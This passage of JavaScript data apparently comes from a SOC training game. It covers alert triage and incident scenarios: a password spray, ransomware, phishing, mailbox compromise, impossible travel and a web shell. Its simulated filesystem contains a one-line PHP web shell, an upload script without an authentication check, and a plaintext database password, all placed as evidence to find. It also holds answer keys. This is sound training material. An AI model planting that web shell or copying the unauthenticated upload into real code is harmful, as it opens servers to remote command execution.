  files:[['C:\\Users\\adm.kline\\Downloads\\tlx.exe','ransomware payload, unsigned',1],['C:\\Tools\\PsExec64.exe','admin tool (Sysinternals), signed','PsExec is a real admin tool. It is evidence of how they spread, not the malware.']]},
 tlInfected('tl-ws-03','dispatch1'),tlInfected('tl-ws-05','dispatch3'),tlInfected('tl-ws-08','accounts2'),
 Object.assign(tlInfected('tl-fs-01','svc-files'),{alert:'Ransomware: encrypting shares \\\\fleet and \\\\invoices'}),
 ...['tl-ws-01','tl-ws-02','tl-ws-04','tl-ws-06','tl-ws-07'].map((id,i)=>({id,user:['dispatch2','driverdesk','accounts1','warehouse1','warehouse2'][i],ip:'10.70.0.'+(31+[0,1,3,5,6][i]),noIso:`${id} shows no signs of compromise. Isolating clean PCs stops staff working without slowing the attacker.`})),
 {id:'tl-app-01',user:'svc-dispatch',ip:'10.70.0.40',noIso:'tl-app-01 runs truck dispatch and shows no signs of compromise. Isolating it stops every delivery in the city.'},
 {id:'tl-dc-01',user:'-',ip:'10.70.0.5',risk:'MEDIUM',alert:'Many logons by adm.kline',noIsoScope:'Out of scope: the incident order says tl-dc-01 is only isolated with Ivo Brandt\'s approval.'},
 {id:'ledg-fs-01',ten:'Ledgerline Accounting',user:'svc-files',ip:'10.50.0.10'}]};

/* ---------- SOC certification lab data ---------- */
const CERT_SIGNINS=(()=>{const r=socRng(690),ev=[],D='@harborfreight.hb',users=['r.hale','a.nunez','b.chu','c.dorn','d.ek','e.fry','f.gill','g.holt','h.iqbal','i.jung','j.kerr','k.lowe','l.marr','m.nash','n.orr'];
 let t=1*3600+3*60;for(const u of users){t+=5+Math.floor(r()*6);const ok=u==='r.hale';ev.push(signin(t,u+D,'198.51.100.77',{result:ok?'Success':'Failure',code:ok?'0':'50126',mfa:ok?'Not registered':'n/a',loc:'Unknown (hosting provider)',dev:'Unknown'}))}
 for(let t2=6*3600;t2<8*3600;t2+=200+Math.floor(r()*600)){const u=users[Math.floor(r()*users.length)];ev.push(signin(t2,u+D,'192.0.2.'+(20+Math.floor(r()*60)),{}))}
 ev.push(signin(7*3600+3*60,'c.dorn'+D,'192.0.2.31',{result:'Failure',code:'50126',mfa:'n/a'}));
 return bySecond(ev)})();

addJobs([
/* ---------- Triage 1: brute force ---------- */
{id:'soc-tri1',track:'soc',type:'tri',v:1,code:'BT-0601',name:'Brute-force login alerts',site:'Beacon Tower',client:SOC_LEAD,tx:103,ty:38.5,cash:260,xp:60,rep:6,tools:['siem','logs'],
 brief:'Your first night shift on the Beacon SOC floor. Three sign-in alerts from Saltmarsh Architects are waiting. Give each one a verdict, find out what the attacker got, and tell the client what to do.',
 scope:'Shift ticket BT-0601. In scope: read-only access to the Saltmarsh Architects SIEM workspace (alerts and sign-in logs). Changes go through the client. Signed by Rhea Castellanos.',
 objective:'Give every alert the right verdict and find the account the attacker got into.',
 tip:'Open an alert, read its evidence and the Context box, then pick a verdict. Pivot to the Logs tab to dig.',
 siem:{title:'Beacon SOC · night queue',sub:'Client: Saltmarsh Architects',alerts:[
  {id:'A-2101',sev:'High',time:'02:14',rule:'Password spray: one IP, many accounts',ent:'203.0.113.50 → 26 accounts',f:{'Source IP':'203.0.113.50 (hosting provider, never seen before)','Accounts tried':'26 in about 3 minutes','Pattern':'one password per account','Result':'25 failed, 1 succeeded'},
   pivot:['ip==203.0.113.50','SigninLogs | where IPAddress == "203.0.113.50" | summarize count() by ResultType'],v:'tp',
   ok:'True positive. One outside IP tried one password on every account, and one account let it in. Escalate: that account is compromised.',
   no:{bp:'Is there an approved change for 203.0.113.50 in the Context box? No: only 10.20.0.40 is approved.',fp:'The rule caught exactly what it is built for: one IP, many accounts, and a success at the end. That is a real attack.'}},
  {id:'A-2102',sev:'Medium',time:'01:40',rule:'Brute force: many failed sign-ins from one IP',ent:'10.20.0.40 → 12 accounts, 60 failures',f:{'Source IP':'10.20.0.40 (internal, host HRT-AUDIT-01)','Accounts tried':'12','Failures':'60, no successes','Window':'01:05 to 01:40'},
   pivot:['ip==10.20.0.40'],v:'bp',
   ok:'Benign positive. The failures are real, but CHG-7781 approved this password test from 10.20.0.40 between 01:00 and 03:00. Close it and link the change ticket.',
   no:{tp:'Check the Context box: CHG-7781 is an approved password test from 10.20.0.40, 01:00 to 03:00.',fp:'The rule did not misfire: there really were 60 failed sign-ins. They were approved, which makes this benign, not false.'}},
  {id:'A-2103',sev:'Medium',time:'06:58',rule:'Sign-in from an anonymizer (TOR) IP',ent:'eholm@saltmarsh.hb · 198.51.100.23',f:{'User':'eholm@saltmarsh.hb','IP':'198.51.100.23','Intel match':'threat feed "anon-exits", entry added Dec 8','Sign-in':'success, MFA passed, compliant laptop SA-LT-07'},
   pivot:['user==eholm@saltmarsh.hb','ip==198.51.100.23'],v:'fp',
   ok:'False positive. 198.51.100.23 is Saltmarsh\'s own office internet line, and the threat feed listed it by mistake. Report the bad entry to the feed vendor and allow-list the office IP.',
   no:{tp:'Compare the IP with Known locations in the Context box. It is the office internet line, with MFA passed on a compliant laptop.',bp:'Benign means the rule caught real activity of the kind it looks for. Nobody used TOR here: the intel entry was wrong. That is a false positive.'}}],
  ctx:[{h:'Approved changes',items:['CHG-7781: password strength test by Harbor Red Team from 10.20.0.40, Dec 9 01:00 to 03:00']},{h:'Known locations',items:['198.51.100.23: Saltmarsh office internet line','192.0.2.0/24: staff home broadband']},{h:'Notes',items:['New staff register MFA at the end of their first week. pcole started on Dec 2.']}]},
 logs:{tab:'Logs',title:'SigninLogs · saltmarsh.hb',sub:'Dec 9, 00:00 to 08:00',unit:'sign-ins',ph:'ip==203.0.113.50  ·  or KQL: SigninLogs | where ResultType != "0"',cols:SIGNIN_COLS,alias:SIGNIN_ALIAS,fields:SIGNIN_FIELDS,labels:{client:'Client',dev:'Device'},stat:['ip','user','result','loc'],rows:SM_SIGNINS},
 q:[{label:'Triage A-2101: password spray',flag:'verdict:A-2101',how:'Alerts: open it and pick a verdict.',done:'True positive'},
    {label:'Triage A-2102: brute force from 10.20.0.40',flag:'verdict:A-2102',how:'Alerts: check it against the Context box.',done:'Benign positive (CHG-7781)'},
    {label:'Triage A-2103: TOR sign-in',flag:'verdict:A-2103',how:'Alerts: compare the IP with known locations.',done:'False positive (bad intel entry)'},
    {label:'Account the spray got into',ph:'user',check:a=>/^pcole(@saltmarsh\.hb)?$/.test(a),ok:'Right: pcole@saltmarsh.hb, a new starter with no MFA yet.'},
    {label:'Sign-in attempts from 203.0.113.50',ph:'number',check:['26'],ok:'Yes: 26 attempts, one per account. That is the shape of a spray.'},
    {label:'What should Saltmarsh do about that account first?',choices:['Revoke its sessions, reset the password and register MFA','Email the user to ask if it was them','Delete the account','Nothing: only one sign-in worked'],ok:'Right. End the attacker\'s session, change the password and put MFA in front of it.'}],
 hints:['Open A-2101 in the Alerts tab and read the evidence. The Context box lists approved changes and known locations.','Pivot to the logs. Try: SigninLogs | where IPAddress == "203.0.113.50" | summarize count() by ResultType','Filter ip==203.0.113.50 && result==Success to see which account let the spray in.','A-2102 matches CHG-7781. A-2103 comes from the office line, so the TOR intel is wrong.'],
 learn:'A password spray tries one common password on many accounts to stay under lockout limits. Triage means checking context: an approved change makes a real alert benign, and a bad intel entry makes a false positive. When a spray succeeds, contain the account: revoke sessions, reset the password and enforce MFA.'},

/* ---------- Callout 1: ransomware on one PC ---------- */
{id:'soc-ir1',track:'soc',type:'ir',v:1,callout:1,strict:1,code:'IR-0611',name:'Ransomware note on one PC',site:'Ledgerline Accounting',client:'Marta Lindgren, managing partner',tx:77,ty:92.5,cash:280,xp:65,rep:6,tools:['term'],user:'responder',host:'beacon-edr',
 brief:'Ledgerline Accounting called the SOC: a ransom note just appeared on one PC and files on the shared drive will not open. Contain it before it spreads, find how it got in and what it reached.',
 scope:'Incident IR-0611. In scope: Ledgerline hosts (ledg-*) through the shared EDR console. Hosts of other clients appear in the same console and are out of scope. Signed by Marta Lindgren.',
 objective:'Contain the infected PC, stop the ransomware and find how it got in.',
 tip:'Run edr hosts in the Terminal. Contain first, then investigate.',
 cmds:{edr:edrCmd(LEDG_EDR)},
 fs:D({'callout.txt':F('Callout IR-0611 · Ledgerline Accounting · 09:55\nCaller: Marta Lindgren\n"A note on Kim\'s screen says our files are locked. The shared drive is full of .lkd files."\n\nPlaybook: 1. contain  2. stop it  3. find the way in  4. find what else it reached  5. recover'),'playbook.txt':F('Ransomware first response\n- Isolate the infected host with EDR. Do not power it off: memory holds evidence and sometimes keys.\n- Stop the encrypting process.\n- Work out patient zero and the way in.\n- Check what else it reached (shares, other hosts).\n- Recover from clean, offline backups after reimaging. Do not pay.')}),
 q:[{label:'Isolate the infected PC',flag:'isolate:ledg-ws-07',how:'Terminal: edr isolate <host>',done:'ledg-ws-07 isolated'},
    {label:'Name of the ransomware process',ph:'process name',check:['winhelpsvc.exe','winhelpsvc'],ok:'Right: winhelpsvc.exe, started from %TEMP% and posing as a Windows helper.'},
    {label:'Stop the ransomware process',flag:'kill:ledg-ws-07',how:'Terminal: edr kill <host> <pid>',done:'winhelpsvc.exe stopped'},
    {label:'Email attachment that started it',ph:'file name',check:['invoice_dec.docm','invoice_dec'],ok:'Yes: a macro document posing as an invoice.'},
    {label:'Other machine whose files it encrypted',ph:'host',check:a=>['ledg-fs-01','10.50.0.10'].includes(a.replace(/^[\\/]+/,'').split(/[\\/:\s]/)[0]),ok:'Right: it reached the \\\\clients share on ledg-fs-01 over SMB.'},
    {label:'How should Ledgerline recover?',choices:['Reimage ledg-ws-07, restore the share from the last clean offline backup, and reset kmoss\'s password','Pay the ransom: it is faster','Delete README_LOCKED.txt and reboot','Release the isolation now that the process is stopped'],ok:'Right. Rebuild from clean, restore from offline backups, and assume the user\'s credentials are burned.'}],
 chips:['cat callout.txt','cat playbook.txt','edr hosts','edr procs ledg-ws-07','edr net ledg-ws-07','edr timeline ledg-ws-07','edr files ledg-ws-07','edr isolate '],
 hints:['Run edr hosts. Which host has the ransomware alert?','Isolate it first: edr isolate ledg-ws-07. That cuts it off from the file server.','edr procs ledg-ws-07: find the process running from %TEMP%, then edr kill ledg-ws-07 <pid>.','edr timeline ledg-ws-07 shows the email and its attachment. edr net ledg-ws-07 shows the other host it wrote to.'],
 learn:'Ransomware response: contain first (isolate, do not power off, so memory and evidence survive), then stop the process, find how it got in (here a macro document by email) and what else it reached. Recover from clean, offline backups after reimaging, and reset the user\'s password.'},

/* ---------- Triage 2: phishing click ---------- */
{id:'soc-tri2',track:'soc',type:'tri',v:2,code:'BT-0602',name:'Phishing click investigation',site:'Beacon Tower',client:SOC_LEAD,tx:103,ty:38.5,cash:300,xp:65,rep:6,tools:['siem','logs'],
 brief:'Fenwick & Day, the law firm you helped with a lost laptop, is now a SOC client. Three web alerts came in this morning. Work out which click was dangerous and who else was caught.',
 scope:'Shift ticket BT-0602. In scope: read-only access to the Fenwick & Day SIEM workspace (alerts and web proxy logs). Signed by Rhea Castellanos.',
 objective:'Triage the three alerts, size the phishing campaign and prove whether a password was typed in.',
 tip:'Pivot from each alert to the proxy log. The Method column matters.',
 siem:{title:'Beacon SOC · morning queue',sub:'Client: Fenwick & Day',alerts:[
  {id:'A-2201',sev:'High',time:'09:14',rule:'Click on a known phishing URL',ent:'owen.d → fenwickday.sharedfile-view.hb',f:{'User':'owen.d (Owen Day, partner)','URL':'https://fenwickday.sharedfile-view.hb/s/8841','Domain age':'2 days','Email':'"Settlement_draft.pdf shared with you" to 6 mailboxes at 09:02'},
   pivot:['host contains sharedfile-view','user==owen.d'],v:'tp',ok:'True positive. A two-day-old lookalike domain, a fake sign-in page and a POST with his password. Reset owen.d, revoke his sessions and purge the email from all six mailboxes.',
   no:{bp:'Is this the approved simulation? The simulation in the Context box uses training.trainwise.hb, not sharedfile-view.hb.',fp:'The rule matched a real phishing domain, and the proxy log shows a POST to it. Nothing misfired.'}},
  {id:'A-2202',sev:'Medium',time:'10:05',rule:'User clicked a link in a phishing-style email',ent:'priya.s → training.trainwise.hb',f:{'User':'priya.s','URL':'https://training.trainwise.hb/c/77a1','Email':'"Q4 invoice overdue" from accounts@trainwise-mail.hb','Category':'Security awareness'},
   pivot:['user==priya.s'],v:'bp',ok:'Benign positive. This is the approved TrainWise phishing simulation. Priya clicked, so she gets the short training video, and nobody is at risk.',
   no:{tp:'Check the Context box: TrainWise runs an approved simulation today, and its links go to training.trainwise.hb.',fp:'The rule worked: she really clicked a link in a phishing-style email. The email was an approved test, which makes it benign.'}},
  {id:'A-2203',sev:'Low',time:'09:50',rule:'Click on a URL shortener link',ent:'mark.t → go.fenwickday.hb/q4',f:{'User':'mark.t','URL':'https://go.fenwickday.hb/q4','Went to':'https://portal.fenwickday.hb/docs/q4-review','Rule logic':'alert on any host that starts with go., bit. or t.'},
   pivot:['user==mark.t'],v:'fp',ok:'False positive. go.fenwickday.hb is the firm\'s own link shortener, and the rule matched it only because the name starts with go. Exclude the firm\'s own domains from the rule.',
   no:{tp:'Look at where the link went: portal.fenwickday.hb, the firm\'s own portal. go.fenwickday.hb is listed under Company domains.',bp:'A shortener the firm owns is not what this rule is meant to catch. The rule is too broad, so this is a false positive.'}}],
  ctx:[{h:'Approved activity',items:['TrainWise phishing simulation "Q4 invoice": Dec 9, 10:00 to 12:00, links to training.trainwise.hb']},{h:'Company domains',items:['fenwickday.hb, portal.fenwickday.hb, mail.fenwickday.hb','go.fenwickday.hb (the firm\'s own link shortener)']},{h:'Email trace',items:['"Settlement_draft.pdf shared with you" from docs@sharedfile-view.hb reached 6 mailboxes at 09:02']}]},
 logs:{tab:'Proxy',title:'Web proxy · fenwickday.hb',sub:'Dec 9, 09:00 to 10:50',unit:'requests',ph:'host contains sharedfile-view  ·  user==owen.d && method==POST',
  cols:[{k:'time',l:'Time'},{k:'user',l:'User'},{k:'method',l:'Method'},{k:'host',l:'Host'},{k:'path',l:'Path'},{k:'status',l:'Status'},{k:'cat',l:'Category'}],
  alias:{url:['host','path'],domain:['host'],dest:['host'],http_method:['method'],category:['cat'],src_ip:['src']},labels:{src:'Source IP',kb:'KB'},stat:['host','user','method','cat'],rows:FD_PROXY},
 q:[{label:'Triage A-2201: phishing click',flag:'verdict:A-2201',how:'Alerts: open it and pick a verdict.',done:'True positive'},
    {label:'Triage A-2202: click in TrainWise email',flag:'verdict:A-2202',how:'Alerts: check the Context box.',done:'Benign positive (simulation)'},
    {label:'Triage A-2203: URL shortener click',flag:'verdict:A-2203',how:'Alerts: where did the link go?',done:'False positive (rule too broad)'},
    {label:'Domain of the phishing site',ph:'domain',check:a=>['sharedfile-view.hb','fenwickday.sharedfile-view.hb'].includes(socHost(a)),ok:'Right: sharedfile-view.hb, registered two days ago.'},
    {label:'The other user who opened the phishing page',ph:'user',check:['ines.f'],ok:'Yes: ines.f opened it at 09:31 but sent no POST, so she likely typed nothing. Reset hers anyway, to be safe.'},
    {label:'What shows that owen.d typed his password into the fake page?',choices:['A POST to /login on the phishing site right after he opened it','The page loaded a CSS file','He opened the email twice','The link used HTTPS'],ok:'Right. Opening a page is a GET. Sending a form, like a password, is a POST.'}],
 hints:['Open A-2201 and pivot to the proxy log. Watch the Method column.','Filter host contains sharedfile-view and set Count by to User.','A GET opens a page; a POST sends a form. Who sent a POST?','A-2202 is the approved TrainWise test. A-2203 points at the firm\'s own shortener.'],
 learn:'Scope a phishing click fast: find everyone who visited the domain, and look for a POST, which means a form (often a password) was sent. Approved phishing simulations make benign alerts; rules that match too broadly, like any "go." host, make false positives and need tuning.'},

/* ---------- Callout 2: business email compromise ---------- */
{id:'soc-ir2',track:'soc',type:'ir',v:2,callout:1,code:'IR-0612',name:'Compromised mailbox sending invoices',site:'Marlow Realty',client:'Gemma Marlow, owner',tx:77,ty:38.5,cash:320,xp:70,rep:7,tools:['logs','mail','cfg'],
 brief:'Two Marlow Realty clients phoned: agent Ava Brooks emailed them "updated deposit instructions" with a new bank account. Ava sent nothing of the kind. Find out how the attacker got in, clean up what they changed and lock them out.',
 scope:'Incident IR-0612. In scope: the Marlow Realty mail tenant: audit log, Ava Brooks\'s mailbox (read only) and her account settings. Signed by Gemma Marlow.',
 objective:'Find the attacker\'s access, undo their mailbox changes and lock them out.',
 tip:'Start in the Audit tab: filter on Ava\'s account and look for an IP you do not recognise.',
 logs:{tab:'Audit',title:'Unified audit log · marlowrealty.hb',sub:'Dec 8 and 9',unit:'events',ph:'user==a.brooks@marlowrealty.hb  ·  ip==203.0.113.88',
  cols:[{k:'time',l:'Time'},{k:'user',l:'User'},{k:'ip',l:'Client IP'},{k:'op',l:'Operation'},{k:'detail',l:'Detail'},{k:'loc',l:'Location'}],
  alias:{operation:['op'],userid:['user'],clientip:['ip'],location:['loc']},labels:{client:'Client'},stat:['ip','op','user','loc'],rows:MR_AUDIT},
 mail:{box:'a.brooks@marlowrealty.hb',label:'Inbox and Sent',ro:1,msgs:[
  {id:'p1',from:'DocuSafe <notify@docusafe-sign.hb>',subj:'Listing agreement ready to sign',date:'Dec 8 23:27',hdr:[['Return-Path','<bounce@docusafe-sign.hb>'],['Authentication-Results','spf=pass smtp.mailfrom=docusafe-sign.hb; dkim=pass header.d=docusafe-sign.hb; dmarc=pass']],
   body:'Hi Ava,\n\nThe seller has signed the listing agreement for 14 Harbor View Lane. Please review and sign tonight so we can go live tomorrow.\n\n[Review and sign](https://docusafe-sign.hb/s/4471)\n\nDocuSafe'},
  {id:'s1',tag:'SENT',from:'Ava Brooks <a.brooks@marlowrealty.hb>',to:'jordan.hale@bayfront.hb',subj:'Updated deposit instructions',date:'Dec 9 00:10',hdr:[['X-Originating-IP','203.0.113.88']],
   body:'Hi Jordan,\n\nDue to a routine audit, our escrow bank details have changed. Please send your deposit to the new account in the attached instructions, today if you can, so we do not lose the closing date.\n\nBest,\nAva Brooks\nMarlow Realty',att:[{n:'Deposit_instructions.pdf',sz:'88 KB',info:'A PDF with a new bank account at "Bay Coast Bank". Marlow\'s real escrow account has not changed.'}]},
  {id:'m3',from:'Gemma Marlow <g.marlow@marlowrealty.hb>',subj:'Open house Saturday',date:'Dec 8 16:02',body:'Ava, can you cover the 11:00 open house on Saturday?\n\nGemma'},
  {id:'m4',from:'Bay Coast Escrow <escrow@baycoastescrow.hb>',subj:'Closing schedule for 14 Harbor View Lane',date:'Dec 8 11:20',body:'Hi Ava,\n\nClosing is set for Dec 15. Our wiring details are unchanged. As always, buyers should confirm by phone before sending money.\n\nBay Coast Escrow'}]},
 cfg:{tab:'Mailbox',title:'Admin center · a.brooks@marlowrealty.hb',sub:'Marlow Realty mail tenant',
  groups:[{t:'Account security',f:[{k:'revoke',l:'Sign out of every session (revoke tokens)',type:'tog',v:false,h:'Ends any session the attacker holds, even one from a stolen cookie.'},{k:'reset',l:'Reset the password and force a change',type:'tog',v:false},{k:'mfa',l:'MFA method',type:'sel',o:['Push: approve or deny','Push with number matching','Security key (phishing-resistant)'],v:0}]},
   {t:'Forwarding',f:[{k:'fwd',l:'Forward all mail to',type:'txt',v:'brooks.marlow.realty@quickmail.hb',ph:'empty means no forwarding'}]}],
  rules:{t:'Inbox rules',cols:[['name','Name'],['cond','When a message arrives'],['act','Do this']],acts:null,rows:[
   {name:'.',cond:'subject or body has invoice, payment, bank, deposit',act:'move to RSS Subscriptions, mark as read',on:true,note:'created Dec 8 23:52 from 203.0.113.88'},
   {name:'Newsletters',cond:'from news@halvernhomes.hb',act:'move to Newsletters',on:true,note:'created Mar 2 by a.brooks'},
   {name:'Closings',cond:'subject has closing',act:'flag and mark important',on:true,note:'created Jun 14 by a.brooks'}],foot:'Rules run top to bottom on every new message.'},
  validate:C=>(!C.rules[1].on||!C.rules[2].on)?'Keep Ava\'s own rules (Newsletters and Closings) on. Only remove what the attacker made.':''},
 q:[{label:'IP the attacker used',ph:'IP address',check:['203.0.113.88'],ok:'Right: 203.0.113.88, in Port Eskel, at 23:29.'},
    {label:'Address the attacker forwarded her mail to',ph:'email address',check:['brooks.marlow.realty@quickmail.hb'],ok:'Yes. Every new message, including replies from clients, went to the attacker too.'},
    {label:'Remove the attacker\'s inbox rule and forwarding',flag:'mbx_clean',how:'Mailbox tab: switch off their rule, clear forwarding, Apply.',test:C=>!C.rules[0].on&&!String(C.v.fwd||'').trim(),done:'Rule off, forwarding cleared'},
    {label:'Lock the attacker out',flag:'mbx_lock',how:'Mailbox tab: revoke sessions, reset the password, pick a stronger MFA method, Apply.',test:C=>C.v.revoke&&C.v.reset&&C.v.mfa>=1,done:'Sessions revoked, password reset, stronger MFA'},
    {label:'How did the attacker get past MFA?',choices:['Ava typed her password into a fake sign-in page and then approved the MFA push it caused','MFA was turned off for her account','They guessed the six-digit code','They stole her phone'],ok:'Right. The fake DocuSafe page passed her password on, and she approved the push it caused at 23:29.'},
    {label:'Who needs a warning, and how?',choices:['Call the 14 clients who got the fake deposit email, on numbers from your own records','Reply-all from Ava\'s mailbox','Post a warning on social media','No one: the rule is gone'],ok:'Right. Use a channel the attacker can not touch, and move fast: stolen deposits leave the account within hours.'}],
 hints:['Audit tab: filter user==a.brooks@marlowrealty.hb. Which IP is not the office (198.51.100.31) or her home (192.0.2.77)?','Filter ip==203.0.113.88 to see everything the attacker did: an inbox rule, forwarding and 14 sent emails.','Mailbox tab: switch off the "." rule and clear forwarding. Then revoke sessions, reset the password, pick number matching or a security key, and Apply.','Mail tab: what arrived at 23:27, two minutes before the attacker signed in?'],
 learn:'Business email compromise: the attacker gets into a mailbox, hides replies with an inbox rule, forwards mail out and sends fake payment details. Undo everything they changed (rules, forwarding), revoke sessions as well as resetting the password, move to phishing-resistant MFA, and warn victims on a channel you trust.'},

/* ---------- Triage 3: impossible travel ---------- */
{id:'soc-tri3',track:'soc',type:'tri',v:3,code:'BT-0603',name:'Impossible-travel sign-in',site:'Beacon Tower',client:SOC_LEAD,tx:103,ty:38.5,cash:340,xp:70,rep:7,tools:['siem','logs'],
 brief:'Bright Smile Dental, where you once verified a locked-out Dr. Patel, triggered three impossible-travel alerts this morning. Only one is an attack. Prove which, and say what happens next.',
 scope:'Shift ticket BT-0603. In scope: read-only access to the Bright Smile Dental SIEM workspace (alerts and sign-in logs). Signed by Rhea Castellanos.',
 objective:'Triage the three alerts and size up the real one.',
 tip:'For each alert, check the second IP against Known locations in the Context box.',
 siem:{title:'Beacon SOC · morning queue',sub:'Client: Bright Smile Dental',alerts:[
  {id:'A-2301',sev:'High',time:'08:21',rule:'Impossible travel',ent:'spatel · Halvern Bay 08:02 → Port Eskel 08:19',f:{'User':'spatel@brightsmile.hb','First sign-in':'08:02 Halvern Bay office, MFA passed','Second sign-in':'08:19 Port Eskel (7,900 km), unknown Linux device','Result':'password accepted, MFA push denied'},
   pivot:['user==spatel@brightsmile.hb'],v:'tp',ok:'True positive. Nobody travels 7,900 km in 17 minutes. The attacker has the right password and tried to wear Sam down with push prompts. MFA held, but the password must change now.',
   no:{bp:'Is Port Eskel a known location or approved travel? Check the Context box: it is not.',fp:'The rule caught exactly what it is for: two far-apart sign-ins minutes apart, the second on an unknown device with the right password.'}},
  {id:'A-2302',sev:'Medium',time:'08:05',rule:'Impossible travel',ent:'achen · Halvern Bay 07:45 → Northport 08:05',f:{'User':'achen@brightsmile.hb','Second sign-in IP':'192.0.2.10','Device':'BS-LT-03 (compliant, managed)','MFA':'passed'},
   pivot:['user==achen@brightsmile.hb'],v:'bp',ok:'Benign positive. 192.0.2.10 is the practice\'s own VPN exit in the Northport cloud region. Amy connected her managed laptop to the VPN: real activity, expected and approved.',
   no:{tp:'Look up 192.0.2.10 under Known locations: it is the practice VPN exit. Same managed laptop, MFA passed.',fp:'The sign-in through the VPN really happened and the rule matched it as designed. It is expected activity, so it is benign.'}},
  {id:'A-2303',sev:'Low',time:'08:35',rule:'Impossible travel',ent:'lortiz · Halvern Bay 08:30 → Port Eskel 08:34',f:{'User':'lortiz@brightsmile.hb','Second sign-in IP':'198.51.100.80','Geo-IP says':'Port Eskel','Device':'BS-WS-01, the front desk PC (compliant)'},
   pivot:['ip==198.51.100.80'],v:'fp',ok:'False positive. 198.51.100.80 is the new office fiber line, and the geo-IP database still places it in Port Eskel. Lena never left the front desk. Fix the location data or add the line as a known location.',
   no:{tp:'Check Known locations: 198.51.100.80 is the new office fiber line, and the device is the front desk PC.',bp:'Nobody traveled or used a VPN: the geo-IP data is simply wrong. A rule firing on bad data is a false positive.'}}],
  ctx:[{h:'Known locations',items:['198.51.100.61: office internet (old line)','198.51.100.80: office fiber line, live since Dec 1 (geo-IP still says Port Eskel)','192.0.2.10: practice VPN exit, Northport cloud region']},{h:'Approved travel',items:['None this week']}]},
 logs:{tab:'Logs',title:'SigninLogs · brightsmile.hb',sub:'Dec 9, 07:30 to 08:50',unit:'sign-ins',ph:'user==spatel@brightsmile.hb  ·  or KQL: SigninLogs | where Location has "Port Eskel"',cols:SIGNIN_COLS,alias:SIGNIN_ALIAS,fields:SIGNIN_FIELDS,labels:{client:'Client',dev:'Device'},stat:['ip','user','mfa','loc'],rows:BS_SIGNINS},
 q:[{label:'Triage A-2301: spatel',flag:'verdict:A-2301',how:'Alerts: open it and pick a verdict.',done:'True positive'},
    {label:'Triage A-2302: achen',flag:'verdict:A-2302',how:'Alerts: check the second IP.',done:'Benign positive (practice VPN)'},
    {label:'Triage A-2303: lortiz',flag:'verdict:A-2303',how:'Alerts: check the second IP.',done:'False positive (wrong geo-IP)'},
    {label:'IP the attacker used against spatel',ph:'IP address',check:['203.0.113.200'],ok:'Right: 203.0.113.200, on an unknown Linux machine.'},
    {label:'MFA pushes Dr. Patel denied',ph:'number',check:['3'],ok:'Yes, three in under two minutes. That is push fatigue: the attacker hopes you tap Approve to make it stop.'},
    {label:'What should Bright Smile do for spatel now?',choices:['Reset his password, since the attacker has it, and keep MFA on with number matching','Turn off MFA so he stops getting prompts','Nothing: MFA blocked them','Delete his account'],ok:'Right. MFA held this time, but a known password is one tired tap away from a breach.'}],
 hints:['Open each alert. For each second sign-in, check the IP against Known locations.','Pivot: user==spatel@brightsmile.hb. Look at the Result and MFA columns.','Count the rows from 203.0.113.200: each one is a denied push.','A-2302 is the practice VPN. A-2303 is the new office line with wrong geo-IP data.'],
 learn:'Impossible travel alerts compare sign-in places and times. Check known locations first: VPN exits and new office lines cause benign alerts and false positives. A real one with denied MFA pushes means the password is stolen: reset it, keep MFA and turn on number matching to stop push fatigue.'},

/* ---------- Callout 3: web shell ---------- */
{id:'soc-ir3',track:'soc',type:'ir',v:3,callout:1,strict:1,code:'IR-0613',name:'Web shell on a shop site',site:'Copperline Outfitters',client:'Dario Fenn, ecommerce manager',tx:81,ty:74.5,cash:360,xp:75,rep:7,tools:['logs','term'],user:'responder',host:'shop-web-01',
 root:D({var:D({www:D({shop:D({'index.php':F('<?php require "app/bootstrap.php"; render_home();'),'config.php':F("<?php\n// Copperline shop settings\n$db_host = '10.90.0.12';\n$db_user = 'shopapp';\n$db_pass = 'Copper-Shop-2024!';\n$payments_key = 'pk_test_hb_000000';\n"),
   admin:D({'upload.php':F("<?php\n// Copperline admin: product image upload\n// TODO: check the admin session here (Dario, Mar 2025)\n$dest = __DIR__ . '/../uploads/' . basename($_FILES['f']['name']);\nmove_uploaded_file($_FILES['f']['tmp_name'], $dest);\necho 'Uploaded';\n")}),
   uploads:D({'ridge-1.jpg':F('[image data]',{sz:48211}),'tidal-2.jpg':F('[image data]',{sz:51200}),'harbor30.jpg':F('[image data]',{sz:44012}),'img_2291.php':F("<?php system($_GET['cmd']); ?>",{o:'www-data',date:'Dec  9 03:14'})})})}),log:D({nginx:D({'README.txt':F('The access log for tonight is in the Access tab.')})})}),
   home:D({responder:D({'callout.txt':F('Callout IR-0613 · Copperline Outfitters · 04:05\nCaller: Dario Fenn\n"Our database alarm went off at 03:17: a huge export nobody ran. Please keep the shop online, it is our busiest week."')})})}),
 home:['home','responder'],start:['var','www','shop'],
 cmds:{edr:edrCmd(CO_EDR)},
 brief:'Copperline Outfitters\' database alarm fired at 03:17: a huge export nobody ran. The client needs the shop to stay online. Find the way in, remove it and say what must change.',
 scope:'Incident IR-0613. In scope: shop-web-01 and shop-db-01 through the EDR console, plus tonight\'s web access log. Keep the shop online. Other clients\' hosts in the console are out of scope. Signed by Dario Fenn.',
 objective:'Find the web shell, remove it and close the hole it came through.',
 tip:'Start in the Access tab: count requests by IP. The Terminal has the web root and the EDR console.',
 logs:{tab:'Access',title:'nginx access.log · shop.copperline.hb',sub:'Dec 9, 02:30 to 03:35',unit:'requests',ph:'ip==192.0.2.140  ·  path contains uploads',
  cols:[{k:'time',l:'Time'},{k:'ip',l:'Client IP'},{k:'method',l:'Method'},{k:'path',l:'Path'},{k:'status',l:'Status'},{k:'bytes',l:'Bytes'}],
  alias:{clientip:['ip'],src:['ip'],url:['path'],uri:['path'],useragent:['ua'],user_agent:['ua']},labels:{ua:'User agent'},stat:['ip','status','method','path'],rows:CO_ACCESS},
 q:[{label:'IP address of the attacker',ph:'IP address',check:['192.0.2.140'],ok:'Right: 192.0.2.140 scanned the site, then used the upload page.'},
    {label:'Path of the web shell',ph:'path',check:a=>['/uploads/img_2291.php','/var/www/shop/uploads/img_2291.php','uploads/img_2291.php','img_2291.php'].includes(a.replace(/\?.*$/,'')),ok:'Yes: a PHP file hiding among product images.'},
    {label:'First command they ran through it',ph:'command',check:['whoami'],ok:'Right: whoami, the classic first question an attacker asks: who am I running as?'},
    {label:'Remove the web shell',flag:'quar:shop-web-01',how:'Terminal: edr quarantine <host> <path>',done:'img_2291.php quarantined'},
    {label:'They read config.php. What must Copperline do now?',choices:['Change the database password and every other secret in config.php','Nothing: they only read it','Delete config.php','Restart the server'],ok:'Right. Anything the attacker read is burned: rotate it.'},
